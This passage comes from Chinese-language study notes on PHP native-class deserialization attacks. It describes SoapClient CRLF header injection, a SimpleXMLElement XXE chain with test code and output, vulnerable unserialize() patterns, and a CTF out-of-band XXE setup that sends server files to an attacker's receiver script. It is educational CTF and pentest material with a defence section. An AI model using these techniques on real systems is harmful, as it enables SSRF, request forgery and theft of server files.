**比基础版多了什么**：`user_agent` 这个参数本来是用来设置 HTTP 请求头里 `User-Agent` 字段的内容，但这里利用了 SoapClient 对这个参数**没有做换行符过滤**这一点，在里面塞了 `\r\n`（HTTP 请求里的换行符），相当于**在一个请求头字段里，硬生生插进去了好几个额外的请求头**（`X-Forwarded-For`、`Content-Type`、`Content-Length`）外加一段请求体（`token=ctfshow`）。这是一种叫 **CRLF 注入 / HTTP 请求走私（request smuggling 的简化版）**的技巧：目的是伪造请求头里的 `X-Forwarded-For: 127.0.0.1`，让 `flag.php` 误以为这次请求是从本机（127.0.0.1）发起的，从而绕过"只允许本机访问"这类基于来源 IP 的权限检查，拿到本该只有服务器自己能看到的 flag 内容。

---

## 5. 案例 3：`SimpleXMLElement` 类 + `__construct` → XXE 🟡 重要 —— 懂原理，用到会查

### 5.1 利用链条（原理层面）

```
攻击者构造一个 SimpleXMLElement 对象，第一个参数填一个指向攻击者服务器的 URL
        ↓
通过 unserialize() 还原时触发 __construct（这是和前两个案例不一样的地方：
不是"调用不存在的方法"或"当字符串用"，而是反序列化这个动作本身就直接重新执行了构造函数）
        ↓
SimpleXMLElement 的构造函数，在特定参数组合下会把第一个参数当成"要加载的 XML 来源"去请求/读取
        ↓
如果这个来源是攻击者控制的 XML 文件，而文件内容又引入了外部实体（XXE 的经典手法），
就能达到读取目标服务器本地文件、或发起 SSRF 的效果
```

### 5.2 完整链条代码（已实测）——**诚实展示一处和原笔记的冲突**

和前两个案例不一样：这一步**没法给你一份"从头到尾顺畅跑通"的攻击者+服务端代码**，原因我下面用代码直接演示出来，而不是空口说。代码分两段，对应链条的两个关键环节：

```php
<?php
// ========== 案例3链条验证：SimpleXMLElement + __construct -> XXE ==========

// ----- 对应链条第①步：攻击者尝试离线构造 payload -----
// 用一个能正常构造成功的 SimpleXMLElement 对象（合法 XML），单独验证 serialize() 这一步到底行不行
echo "=== 第①步：攻击者尝试用 serialize() 生成 payload ===\n";
$sxe_ok = new SimpleXMLElement('<root><a>1</a></root>');
try {
    $payload = serialize($sxe_ok);
    echo "[攻击者] 生成成功: $payload\n";
} catch (\Throwable $e) {
    echo "[攻击者] serialize() 直接失败: " . $e->getMessage() . "\n";
    echo "        说明：真实 payload 不能靠调用 serialize() 函数生成，需要手写构造反序列化字符串\n";
    echo "        （本次未能完整复现出可用的手写字符串，见笔记第9节待核实）\n\n";
}

// ----- 对应链条第②步：单独验证"假设 unserialize() 成功重建了对象"之后会发生什么 -----
echo "=== 第②步：验证 __construct 一旦被执行，是否真的会去外部发起请求 ===\n";
function vulnerable_reconstruction() {
    try {
        // 这里直接 new，模拟"反序列化重建对象"这一步必然带来的效果：
        // PHP 重建这个对象时，效果上等价于重新跑了一遍 __construct
        new SimpleXMLElement('http://127.0.0.1:1/76/oob.xml', 2, true);
    } catch (\Throwable $e) {
        // 这里一定会报错（因为 127.0.0.1:1 没有服务在监听），但报错本身就是证据
        echo "[服务端] 后续解析失败（预期内，因为请求没拿到真实数据）: " . $e->getMessage() . "\n";
    }
}
vulnerable_reconstruction();
```

**我的实测输出**（环境：PHP 8.3.6 + php-xml 扩展）：

```
=== 第①步：攻击者尝试用 serialize() 生成 payload ===
[攻击者] serialize() 直接失败: Serialization of 'SimpleXMLElement' is not allowed
        说明：真实 payload 不能靠调用 serialize() 函数生成，需要手写构造反序列化字符串
        （本次未能完整复现出可用的手写字符串，见笔记第9节待核实）

=== 第②步：验证 __construct 一旦被执行，是否真的会去外部发起请求 ===
PHP Warning:  SimpleXMLElement::__construct(http://127.0.0.1:1/76/oob.xml): Failed to open stream: Connection refused
PHP Warning:  SimpleXMLElement::__construct(): I/O warning : failed to load external entity "http://127.0.0.1:1/76/oob.xml"
[服务端] 后续解析失败（预期内，因为请求没拿到真实数据）: String could not be parsed as XML
```

**这段代码诚实地展示了两件事**：① 第①步的报错**和原笔记直接冲突**——原笔记"`$a = serialize($sxe); echo $a;`"这一步，在 PHP 8.3 上无法通过运行代码生成，不是漏洞没了，而是生成 payload 的方式不该是直接调用 `serialize()`；② 但第②步证明了这条利用链**最关键的前提依然成立**：两条 PHP Warning（`Failed to open stream`、`failed to load external entity`）证明构造函数确实把第一个参数当 URL 发起了请求。

**我联网核实了①报错的来历**：这是 PHP 官方在 2009 年（PHP 5.3 时代，bugs.php.net Bug #49800）主动加上的保护——`SimpleXMLElement` 被标记为"禁止被 `serialize()` 函数直接序列化"，不是某个新版本才加的限制，而是存在了十几年的老规则。`serialize()` 和 `unserialize()` 在 PHP 内部走的不是同一套检查逻辑：`serialize()` 函数本身会主动拒绝，但 `unserialize()` 在重建对象时的内部机制，历史上确实能够绕开这层限制（这也是为什么这类技巧在 CTF 和真实漏洞里一直存在）。**具体怎么手写出一份能通过 `unserialize()` 正确重建的 `SimpleXMLElement` 字符串，涉及 PHP 底层对象序列化格式的细节，我这次没能在实测环境里完整复现，标记为待核实**（见第 9 节），真实场景里建议直接参照公开 CTF 题解里验证过的现成 payload，不要自己从零构造。

### 5.3 看目标代码：什么时候该想到用 `SimpleXMLElement`？

> [!note] 🔎 补充（非原笔记内容）
> 这一类和前两类**判断逻辑不一样**，需要单独说明：`Exception` 要求"后面被当字符串用"，`SoapClient` 要求"后面被调用了方法"，但 `SimpleXMLElement` 这类**依赖对象内部重建逻辑**的原生类，理论上**只要代码走到了 `unserialize()` 这一行，不需要后面再对这个变量做任何操作**，重建过程本身（相当于重新跑一遍构造函数）就已经会触发网络请求。

**这意味着**，即使是下面这几种"看起来人畜无害、根本没对返回值做什么"的目标代码，理论上也可能已经构成攻击面：

```php
<?php
// ------------------------------------------------------------
// 场景①：缓存预热
// 业务背景：系统启动时，把一批常用配置缓存文件提前加载进内存，减少首次请求的延迟
// ------------------------------------------------------------
class ConfigWarmer {
    public function warmupFromCache($cacheFilePath) {
        $raw = file_get_contents($cacheFilePath);

        unserialize($raw);
        // <- 识别信号：这一行返回值都没接，纯粹"预热"用途，
        //    但理论上只要走到这一行，对象重建就可能已经发生
    }
}

// ------------------------------------------------------------
// 场景②：自定义 Session 处理器
// 业务背景：框架允许自定义 session 的读取方式，很多项目会把 session 存在 Redis
// ------------------------------------------------------------
class RedisSessionHandler implements SessionHandlerInterface {
    public function read($sessionId) {
        $raw = $this->redis->get("sess:$sessionId");

        $data = unserialize($raw);
        // <- 识别信号：这里返回值虽然被赋了值、后面也 return 了出去，
        //    但函数本身没有对 $data 做任何"字符串使用"或"方法调用"，
        //    如果攻击面成立，光靠这一行就可能已经触发
        return $data;
    }
}

// ------------------------------------------------------------
// 场景③：请求元数据调试日志
// 业务背景：网关在处理请求前，会先检查某个自定义请求头是否是合法的序列化格式，
//          仅用于记录调试信息，并不会真的使用解析出来的内容
// ------------------------------------------------------------
class RequestInspector {
    public function debugIncomingPayload($headerValue) {
        $decoded = base64_decode($headerValue);

        @unserialize($decoded);
        // <- 识别信号：加了 @ 抑制报错，返回值直接丢弃，
        //    看起来像是"顺手检查一下格式"，但这一行本身就是反序列化点
    }
}
```

**这 3 个场景和前两类技术（`Exception`/`SoapClient`）要求的目标代码最大的区别**：前两类你必须在反序列化点**后面**找到"字符串使用"或"方法调用"的痕迹才能判断能不能用；而 `SimpleXMLElement` 这类依赖内部重建机制的原生类，**你甚至不需要往下找**，只要确认这一行 `unserialize()` 本身能被攻击者的数据触达，理论上就值得一试——这也是为什么代码审计时，碰到任何一处 `unserialize(用户可控数据)`，都不该因为"后面好像没干什么"就轻易放过。

**诚实说明我的实测局限**：我已经实测确认了"直接 `new SimpleXMLElement(url)` 会真的发起网络请求"（见 5.2 节），但**没能验证"真正通过 `unserialize()` 重建"这条路径是否触发相同效果**——因为第 5.2 节已经证明 `serialize()` 这条生成 payload 的路直接走不通，我没有可用的手写字符串去跑这个验证。**这条"只要反序列化点存在就够了，不需要任何后续动作"的判断，我是基于 SimpleXMLElement 这类内部类的通用重建机制推测的，还没有在我的实测环境里亲眼证实，标记为待核实**（见第 10 节）。真实场景里遇到这类原生类，建议优先用公开验证过的 `phpggc` 工具生成的 payload 去测，而不是完全依赖这条推测自己判断。

### 5.3.1 把 `__construct` 当成"看得懂的 PHP 代码"来理解

构造函数的真实参数名我用反射工具查过（不是凭记忆编的），一共 5 个：`$data`、`$options`、`$dataIsURL`、`$namespaceOrPrefix`、`$isPrefix`。结合 5.2 节已经实测过的"第一个参数会被当 URL 去请求"这个行为，等价伪代码大概是这样：

```php
<?php
// 同样不是真实源码（真实实现在 libxml 这个 C 库里），是结合反射查到的参数名
// + 已实测行为反推出的等价逻辑
class SimpleXMLElement等价逻辑示意 {
    public function __construct($data, $options = 0, $dataIsURL = false, $namespaceOrPrefix = '', $isPrefix = false) {
        if ($dataIsURL) {
            // 第5.2节已实测验证的行为：会真的去请求 $data 这个地址
            $xmlContent = file_get_contents($data);
        } else {
            // $dataIsURL 是 false（默认）时，$data 本身就直接当成 XML 文本内容
            $xmlContent = $data;
        }
        // $options 是 libxml 的解析选项，某些取值（比如允许加载外部实体）
        // 正是 XXE 能够读取/请求额外内容的开关
        $this->parseXml($xmlContent, $options);
    }
}
```

**这段伪代码回答你的问题"该往 `SimpleXMLElement` 里塞什么数据"**：

| 你想控制的效果 | 对应要塞的数据 | 依据 |
|---|---|---|
| 让它把"攻击者控制的地址"当成 XML 来源去请求 | 第一个参数 `$data` 填一个 URL，**并且**第三个参数 `$dataIsURL` 必须填 `true` | 第 5.2 节已实测：`$dataIsURL=true` 时确实发起了网络请求；原笔记的 payload 第三个参数正是 `true` |
| 决定解析这份 XML 时允不允许"玩外部实体"这些 XXE 常用花招 | 第二个参数 `$options`（libxml 常量，比如原笔记用的 `2`） | 我没有逐个实测每个 libxml 常量的效果，具体哪个值对应哪种能力建议查 PHP 官方手册的 `libxml` 预定义常量表，标记为待核实 |
| XML 里的命名空间相关处理（不常用于基础 XXE） | 第四、五个参数 `$namespaceOrPrefix`/`$isPrefix` | 原笔记的三个利用案例都没用到这两个参数，默认值即可 |

**一句话总结该怎么用**：和前两个案例的区别在于——`Exception` 和 `SoapClient` 你塞的是"属性值"（构造完对象后，序列化字符串里的字段），而 `SimpleXMLElement` 你塞的是"构造函数的参数"，这些参数在对象被正常 `new` 出来的那一刻就已经决定了行为，这也是为什么第 5.2 节反复强调"重建等价于重新跑一遍 `__construct`"——因为这个类的攻击面，从一开始就完全压在构造函数的参数上。

### 5.4 真实 CTF 案例：[SUCTF 2018]Homework

这道题展示的是"XXE читается远程文件"的完整利用链，分三个文件：

| 文件 | 放在哪 | 作用 |
|---|---|---|
| `oob.xml` | 攻击者自己的服务器 | 被目标服务器的 `SimpleXMLElement` 构造函数请求到后加载，里面定义了一个"外部实体"，再去请求下一个文件 `send.xml` |
| `send.xml` | 攻击者自己的服务器 | 定义了"把目标服务器上某个文件（比如 `x.php`）用 base64 编码后，当参数发给 `send.php`"这个外部实体 |
| `send.php` | 攻击者自己的服务器 | 一个普通接收脚本，把发来的内容写进 `result.txt`，相当于攻击者的"接收口" |

**整条链串起来讲**：目标服务器被诱导去请求了 `oob.xml` → 这个文件又让目标服务器去请求 `send.xml` → `send.xml` 里定义的外部实体让目标服务器**读取自己本地的 `x.php` 源码**、编码后**主动发给攻击者的 `send.php`** → 攻击者的 `send.php` 把收到的内容存下来。**全程目标服务器完全不知道自己在"偷文件给外人"，这正是 XXE 结合"带外数据传输（OOB，Out-Of-Band）"的典型手法**——当目标服务器不会直接把读取结果显示给你看时，就换一种方式，让它主动把结果"寄"到你自己的服务器上。

---

## 6. 实战怎么用

- **什么时候该想到"原生类利用"**：拿到一个反序列化点，但**没有源码、或者看了源码也找不到能用的自定义类**时，优先想这条路，而不是死磕 POP 链。
- **第一步永远是确认环境**：PHP 版本、装了哪些扩展（`soap`？`xml`？），直接决定了 `SoapClient`/`SimpleXMLElement` 这类依赖扩展的类能不能用。信息来源可以是报错回显、`phpinfo()` 泄露、或者第三方指纹库。
- **优先级建议**：`Exception` 几乎总能用（语言核心自带，不依赖扩展）→ 先用它验证"这个点真的能反序列化并触发魔术方法"；确认可行后再根据目标装了什么扩展，升级到 `SoapClient`（SSRF）或别的内置类。
- **工具化**：真实渗透里不建议从零手写这些 payload，优先用 `phpggc`（Generic Gadget Chains 工具）看看有没有现成的，或者直接本地起一个和目标相同版本的 PHP，用第 2 节的扫描脚本 + 手工验证来生成。

## 7. 防御视角

- `Exception`/`Error` 这类必然存在、无法被"禁止使用"的核心类，没法从"不让用这个类"的角度防御，只能从**根上杜绝反序列化用户输入**（见上一篇第 3.2 节的 `allowed_classes` 白名单）。
- 如果业务确实需要反序列化，`allowed_classes` 白名单是目前最有效的防御——哪怕攻击者构造出再精巧的原生类 payload，不在白名单里就直接被拒绝还原成对象。
- 对于 `SoapClient`，还可以在网络层面做**出站流量限制**（服务器不允许随意对内网发起请求），把 SSRF 的危害范围兜底住。

## 8. 易错点

- **把"案例演示代码"和"真实攻击 payload"混为一谈**：第 5 节已经证明了"用 `serialize()` 函数生成 `SimpleXMLElement` payload"这条路在 PHP 层面直接被挡掉，照抄网上笔记的代码自己跑一遍序列化，大概率会报错，不代表这个利用方式失效，而是生成 payload 的方式本身就不该是直接调用 `serialize()`。
- **忽略扩展依赖**：看到 `SoapClient`/`SimpleXMLElement` 这类类名就直接套用，不检查目标环境是否真的加载了对应扩展，payload 发过去只会在目标那边直接报"类不存在"，什么效果都没有。
- **SoapClient 的 SSRF 以为能直接读到响应内容**：实测能看到的只是"连接是否建立/报错信息"，`__call` 本身不会把远程响应内容回显给你，真实利用往往要结合**延时判断**（内网端口开放 vs 关闭的连接耗时不同）或**带外数据传输**（像第 5.3 节 XXE 案例那样让目标主动把数据发给你）来间接拿到信息。

## 9. 自测（先自己想，再看答案）

1. 为什么这三个案例都没有用到"自己写的 POP 链"，却依然能攻击成功？
2. 场景题：你发现一个反序列化点，目标 PHP 环境确认没有装 `soap` 扩展，这时候还能用 `SoapClient` 的 payload 吗？
3. 排错题：你照抄了一份网上的 `SimpleXMLElement` XXE payload 去攻击目标，目标返回"Fatal error: Uncaught Exception: Serialization of 'SimpleXMLElement' is not allowed"，这说明什么？

<details>
<summary>参考答案</summary>

1. 因为 `Exception`、`SoapClient`、`SimpleXMLElement` 都是 **PHP 语言或标准扩展自带**的类，天生就实现了危险的魔术方法，攻击者不需要目标项目里有任何自定义代码，只要目标用的是 PHP 并且反序列化了用户输入，这些类"随时随地都在那儿"可以直接拿来用。
2. 不能。`SoapClient` 依赖 `soap` 扩展，没装这个扩展，这个类在目标环境里根本不存在，反序列化出来的只会是一个"不完整的类"（`__PHP_Incomplete_Class`），不会触发任何真实的 `__call` 逻辑。
3. 这说明**这个报错不是来自目标的反序列化点本身，而是来自你（或工具）在生成 payload 的某一步直接调用了 `serialize()` 函数**——这个异常是 `serialize()` 自己抛出来的保护机制，和目标服务器的 `unserialize()` 处理逻辑无关。应该检查生成 payload 的脚本，看是不是哪一步不小心调用了 `serialize($sxe)` 而不是直接手写/修改已有的序列化字符串。

</details>

## 10. 待核实 / 存疑

- `SimpleXMLElement` 真实可用的 XXE payload 具体怎么手写构造（绕开 `serialize()` 函数本身的限制），我这次实测没能完整复现，这部分留待你后续结合公开 CTF 题解（如 [SUCTF 2018]Homework 的官方 writeup）或 `phpggc` 工具生成的现成 payload 核对。
- 第 5.3 节提到的"`SimpleXMLElement` 只要反序列化点存在就够了，不需要任何后续动作"这条判断，是基于内部类通用重建机制的推测，我没能用真实的 `unserialize()` 字符串实测验证，和上面这条待核实是同一个根源问题（都卡在生成不了可用的手写 payload）。
- 你原笔记开头贴的三个参考链接（xz.aliyun.com、anquanke.com、blog.csdn.net）均为中国大陆站点，是你原始课堂笔记自带的参考资料，我没有把它们当作本篇的信息来源去核实内容（按你的要求，研究类内容只采信非中国大陆来源），仅作为"原笔记出处"保留在此供你自己对照。

## 11. 来源

- 原笔记 / 课程：小迪安全课堂笔记（原生类利用部分），原笔记自带参考链接：xz.aliyun.com/news/8792、anquanke.com/post/id/264823、blog.csdn.net/cjdgg/article/details/115314651（均为你原始资料，未被我用作信息来源）
- 实测：本机容器环境，PHP 8.3.6 (cli)，Ubuntu 24.04，额外安装 php-soap、php-xml 扩展，覆盖第 2、3.2-3.5、4.2-4.3.1、5.2-5.3.1 节全部代码示例；其中 4.3.1 节额外起了本地 HTTP 服务器做真实抓包，不是凭文档推测
- 反射核实：`Exception` 私有属性列表、`SoapClient`/`SimpleXMLElement` 构造函数真实参数名，均用 `ReflectionClass`/`ReflectionMethod` 直接查出，不是凭记忆编的
- 联网核实（非中国大陆来源）：PHP 官方 Bug Tracker，关于 `SimpleXMLElement` 禁止 `serialize()` 的历史讨论（Bug #49800）—— bugs.php.net；PHP 官方手册 `unserialize()` 页面 —— php.net